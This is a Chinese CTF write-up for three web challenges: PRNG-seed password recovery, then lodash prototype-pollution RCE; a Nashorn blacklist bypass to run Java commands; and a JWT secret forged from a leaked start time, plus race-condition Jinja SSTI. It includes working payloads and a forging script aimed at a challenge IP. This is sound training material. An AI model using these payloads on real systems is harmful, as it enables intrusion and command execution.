# WEEK5 WEB WRITE UP
## 小W和小K的故事（最终章）
访问https://靶机地址/

可见一个登录界面

下载附件，可见文件app.js中有
```
let users = {
    'admin': {
        name: 'admin',
        password: rng.getRandomString(16),
        isAdmin: true,
    },
    'guest': {
        name: 'guest',
        password: "123456",
        isAdmin: false,
    }
}
```
可知设置了两个用户
| 用户名 | 密码                    |
| ------ | ----------------------- |
| admin  | rng.getRandomString(16) |
| guset  | 123456                  |

继续查看admin的密码，可知**rng**在`const rng = new random(114514);`处定义，而**random**在`const random = require('./utils/Random');`处定义，打开文件`./utils/Random.js`，可以看到Random类
```
class Random {
    constructor(seed) {
        this.seed = (seed || Date.now()) % 998244353;
    }
    next() {
        this.seed = (this.seed * 48271) % 998244353;
        return this.seed;
    }
    getRandomInt(min, max) {
        return min + (this.next() % (max - min));
    }
    getRandomFloat(min, max) {
        return min + Math.sin(getRandomInt(0, 10000)) * (max - min);
    }
    getRandomString(length) {
        const charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        let result = "";
        for (let i = 0; i < length; i++) {
            result += charset.charAt(this.getRandomInt(0, charset.length));
        }
        return result;
    }
}
```

分析代码可知，当seed不变时，生成的随机数是确定的，因为seed=114514，所以admin的密码是一个定值，可以直接算出admin的密码

在app.js中
```
app.use(session({
    name: 'session',
    secret: rng.getRandomString(16),
    resave: false,
    saveUninitialized: true,
    cookie: { maxAge: 3600000 }
}))

let users = {
    'admin': {
        name: 'admin',
        password: rng.getRandomString(16),
        isAdmin: true,
    },
    'guest': {
        name: 'guest',
        password: "123456",
        isAdmin: false,
    }
}
```
`secret: rng.getRandomString(16),`、`password: rng.getRandomString(16),`前后两次调用了getRandomString(16)，那么可以在程序Random.js的最后添加以下代码
```
rng = new Random(114514);
session_secret = rng.getRandomString(16);
admin_password = rng.getRandomString(16);
console.log("admin password="+admin_password);
```
然后运行，就能在控制台看到
>admin password=XrfGpmeEFZmz8NDZ

回到https://靶机地址/login ,使用**admin**|**XrfGpmeEFZmz8NDZ**即可成功以管理员身份登录

接下来继续分析app.js
```
app.post('/addUser', adminAuth, async function (req, res, next) {
    lodash.defaultsDeep(users, req.body);
    res.redirect(302, '/admin');
})
```
发现原型链污染点，访问这个网页需要管理员权限，现在已经是了，然后进入用户管理界面/admin，打开BP抓包，发送添加用户请求到/addUser

抓包后发现请求体为
>{"1":{"name":"1","password":"1","isAdmin":false}}

改包为原型链污染payload，尝试访问原型的属性
>{"\_\_proto\_\_": {"outputFunctionName": "x;return global.process.mainModule.require('child_process').execSync('cat /flag').toString();x"}}

毫无变化，尝试通过构造函数访问原型
>{"constructor": {"prototype": {"outputFunctionName": "x;return global.process.mainModule.require('child_process').execSync('cat /flag').toString();x"}}}

刷新界面成功获得flag{flag内容}，尝试提交，成功

---
## 眼熟的计算器
访问https://靶机地址/ ，访问后获得一个网页计算器界面

下载附件可以看到一个dockerfile，一个start.sh，一个app.jar

使用bandizip解压app.jar，然后在BOOT-INF/org/example/newstar/controller文件夹中找到NewstarController.class，再改文件中
```
public class NewstarController {
   private String[] BLACKLIST = new String[]{"import", "java.lang.Runtime", "new"};
   
   private String calculate(String content) throws Exception {
      String[] var2 = this.BLACKLIST;
      int var3 = var2.length;

      for(int var4 = 0; var4 < var3; ++var4) {
         String word = var2[var4];
         if (content.contains(word)) {
            return "Blacklisted word detected: " + word;
         }
      }

      Object result = (new ScriptEngineManager()).getEngineByName("js").eval(content);
      return result.toString();
   }
}
```
说明输入黑名单包括{"import", "java.lang.Runtime", "new"}，使用contains()检测

接下来输入
| 输入内容                                                                                                                                            | <a style="color:red">报错</a>/返回值                                                          |
| --------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------- |
| 7*7                                                                                                                                                 | 49(基本功能无差错)                                                                            |
| Java.type('java.lang.Runtime').getRuntime().exec('cat /flag')                                                                                       | <p style="color:red">Blacklisted word detected: java.lang.Runtime</p>(触发黑名单检测，需绕过) |
| Java.type('java.lang.Run'+'time').getRuntime().exec('cat /flag')                                                                                    | java.lang.UNIXProcess@e491e08(绕过成功，但需要读取输出。)                                     |
| new Java.type('java.util.Scanner')(Java.type('java.lang.Run'+'time').getRuntime().exec('cat /flag').getInputStream()=).useDelimiter("\\\\A").next() | <p style="color:red">Blacklisted word detected: new</p>(触发黑名单检测，需绕过)               |
| 思考能否用静态方案绕过                                                                                                                              |
| Java.type("java.nio.file.Files").readAllLines(Java.type("java.nio.file.Paths").get("/flag"))                                                        | [flag{flag内容}]                                                                              |

找到flag，尝试提交，成功

---
## 废弃的网站
访问https://靶机地址/ ，可以看见一个静态页面

下载附件，发现有两个用户，分别为

    "admin": {"id": 1, "role": "admin", "name": "Administrator"},
    "guest": {"id": 2, "role": "guest", "name": "Guest User"},
并且使用的是JWT编码的session

接下来把cookie改为1，然后刷新界面，界面变化，显示

    Session expired. Please log in again. System has been running 360 seconds.
给出了系统运行时间，知道了格式，根据app.py中的代码
```
time_started = round(time.time())
APP_SECRET = hashlib.sha256(str(time_started).encode()).hexdigest()
```
所以只要知道系统开始运行的时间戳，就能算出admin的session

编写python程序实现
```
import requests
import jwt
import hashlib
import time
import re

def get_system_start_time(target_url):  #获取时间戳 
    # 访问首页获取当前cookie
    response = requests.get(f"{target_url}/", allow_redirects=False)
    current_cookie = response.cookies.get('session')
    print(f"当前cookie: {current_cookie}")
    
    # 通过错误信息获取运行时间
    cookies = {'session': 'abc'}
    response = requests.get(f"{target_url}/admin", cookies=cookies, allow_redirects=False)
    error_msg = response.text
    
    # 提取运行时间
    match = re.search(r"System has been running (\d+) seconds", error_msg)
    if match:
        runtime_seconds = int(match.group(1))
        
        current_time = int(time.time())
        start_time_candidate = current_time - runtime_seconds
        
        # 在前后10秒范围内搜索正确的时间戳
        for offset in range(-10, 11):
            test_time = start_time_candidate + offset
            app_secret = hashlib.sha256(str(test_time).encode()).hexdigest()
            
            guest_payload = {"id": 2, "role": "guest", "name": "Guest User"}
            test_cookie = jwt.encode(guest_payload, app_secret, algorithm='HS256')  #进行时间戳正确性验证
            
            if test_cookie == current_cookie:
                return test_time, app_secret
    
    return None, None

def generate_admin_session(start_time, app_secret):
    admin_payload = {
        "id": 1,
        "role": "admin", 
        "name": "Administrator"
    }
    admin_jwt = jwt.encode(admin_payload, app_secret, algorithm='HS256')
    return admin_jwt

def main():
    TARGET_URL = "http://39.106.48.123:27711/"
    
    start_time, app_secret = get_system_start_time(TARGET_URL)
    admin_session = generate_admin_session(start_time, app_secret)
    
    print(f"系统启动时间戳: {start_time}")
    print(f"Admin Session: {admin_session}")

if __name__ == "__main__":
    main()
```
运行程序，会显示
>当前cookie:……
系统启动时间戳:timestamp
Admin Session:……

现在已知了admin session，把cookie换成admin session，且访问/admin界面即可看到

    Welcome Back, Administrator
回到app.py，可以发现
```
@app.route("/admin", methods=['GET'])
@admin_required
def admin_panel():
    return render_template_string("Welcome Back, %s" % tempuser['name'])
```
此处使用的`Administrator`是`tempuser['name']`而并非`user_data['name']`，可知此处应该可以通过条件竞争来进行SSTI注入

接下来构造用于SSTI的JWT
```
import jwt
import hashlib

def generate_ssti_jwt(start_time, payload):
    app_secret = hashlib.sha256(str(start_time).encode()).hexdigest()
    
    ssti_payload = {
        "id": 1,
        "role": "admin", 
        "name": payload
    }
    
    return jwt.encode(ssti_payload, app_secret, algorithm='HS256')

START_TIME = timestamp
PAYLOAD = "{{7*7}}"

ssti_jwt = generate_ssti_jwt(START_TIME, PAYLOAD)
print(f"SSTI JWT: {ssti_jwt}")
```
接下来就是用这个session和admin用户的session进行条件竞争，打开BP抓包，将用admin的session访问/admin的包截获，发给INTRUDER，将SSTI的session访问/admin的包截获，发给INTRUDER；二者都设置NULL payload，Continue indefinitely，然后开始竞争

过一会后，按长度排序，可以看到响应包长度为191的包返回的内容是

    Welcome Back, 49
SSTI测试成功，接下来把payload改为`{{lipsum.__globals__['os'].popen('cat /flag').read()}}`，重复上述步骤即可获得响应

    Welcome Back, flag{flag内容}
尝试提交，成功